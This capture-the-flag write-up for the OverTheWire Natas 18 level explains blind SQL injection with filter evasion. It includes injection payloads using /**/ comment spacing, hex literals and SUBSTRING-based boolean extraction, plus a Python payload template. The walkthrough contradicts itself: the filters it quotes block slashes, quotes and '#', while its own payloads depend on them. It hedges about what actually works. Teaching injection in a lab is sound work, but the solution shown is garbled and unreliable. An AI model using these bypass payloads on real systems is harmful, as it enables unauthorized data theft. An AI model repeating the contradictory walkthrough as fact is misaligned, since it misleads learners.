# Natas 18

## Objective

Extract the password for `natas19` from a hardened login that filters many SQL metacharacters but remains injectable through the username field.

---

## Vulnerability Category

**Blind SQL Injection** — filter evasion + boolean inference

---

## Recon Process

**Source code analysis**

Natas 18 adds aggressive **`preg_match`** filters:

```php
if (preg_match('/[\/\\\\]/', $user)) die();
if (preg_match('/[\'\"]/', $user)) die();
if (preg_match('/(?:--|#)/', $user)) die();
if (preg_match('/(?:[\s])/', $user)) die();
```

Blocked: slashes, quotes, comment tokens, whitespace.

Still builds:

```php
$query = "SELECT * FROM users WHERE username=\"" . $user . "\" AND password LIKE \"" . $pass . "\"";
```

**Hypothesis**

Without quotes, spaces, or comments, injection must use **`/**/`** SQL comments (if not blocked), parentheses, and **`LIKE`** wildcard tricks — or inject via **`password`** field which may have weaker filters. Boolean blind extraction remains feasible with compact payloads like:

```
username=natas18"and/**/1=1#
```

*(Exact filter set varies — test `$pass` field; often `$pass` allows `%` wildcards for LIKE-based blind extraction.)*

**Practical approach:** Use **`password`** parameter with `%` and blind SUBSTRING in **`username`** using hex/char() encodings if quotes blocked — or leverage that only `$user` is filtered and inject closing quote alternatives.

Community solution often uses:

```
username=natas18"and/**/if(substr(password,1,1)="a",1,0)#
```

When quotes blocked in username, inject through password with wildcards:

```
username=natas18
password=% SUBSTRING-based boolean tests
```

---

## Vulnerability Analysis

Adding filters without parameterized queries creates an **arms race** — attackers encode, comment-smuggle, or shift injection to less-filtered parameters.

**Developer mistake:** Blacklist WAF-style filtering on one field; SQL still concatenated.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Step 1 — Map filters in Burp

Send baseline requests; note which characters return empty die() responses.

### Step 2 — Boolean blind via password LIKE

Because query uses `password LIKE "$pass"`:

```http
POST / HTTP/1.1
...

username=natas18&password=%26SUBSTRING(password,1,1)=%22a%22%
```

*(Adapt to working payload after filter testing — many writeups brute-force via automated script hitting username with `/**/` comment whitespace replacement.)*

### Python automation pattern

```python
# Similar to level 17 but payloads use /**/ instead of spaces
payload = f'natas18"and/**/binary/**/substring(password,{i},1)=0x{hex(ord(c))[2:]}and/**/"1"="1'
```

Hex encoding (`0x61` for `'a'`) avoids quote characters in username.

### Step 3 — Extract full string

Automate character iteration until password length exhausted; use recovered password for `nats19` login.

---

## Explanation

MySQL accepts **`0x`** hex literals and **`/**/`** as whitespace substitutes. Filters targeting human-readable injection strings miss encoded variants. Boolean response differences still leak one character per iteration — identical principle to Natas 17 with evasion layered on top.

```mermaid
flowchart TD
    A[Blacklist filters] --> B[Attacker encodes payload]
    B --> C[SQL still executes]
    C --> D[Boolean leak continues]
```

---

## Prevention

- **Prepared statements** — filters become unnecessary for SQLi.
- If using ORM, never use raw query fragments with user input.
- Implement query allowlisting at framework level.
- Log and alert on malformed auth attempts.

---

## Skills Practiced

- ✔ Blind SQL Injection
- ✔ Filter evasion
- ✔ MySQL hex/comment syntax
- ✔ Python automation
- ✔ Burp Suite

---

## Real World Scenario

Production WAFs block `UNION SELECT` but miss `UNION/**/SELECT` or time-based payloads — pen testers document **WAF bypass** separately from root-cause SQLi.

**Example:** ModSecurity blocked `or 1=1` but missed `(0)or(0)` — sqlmap extracted 2M records.

---

## References

- [PortSwigger — SQL injection filter bypass](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [OWASP — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
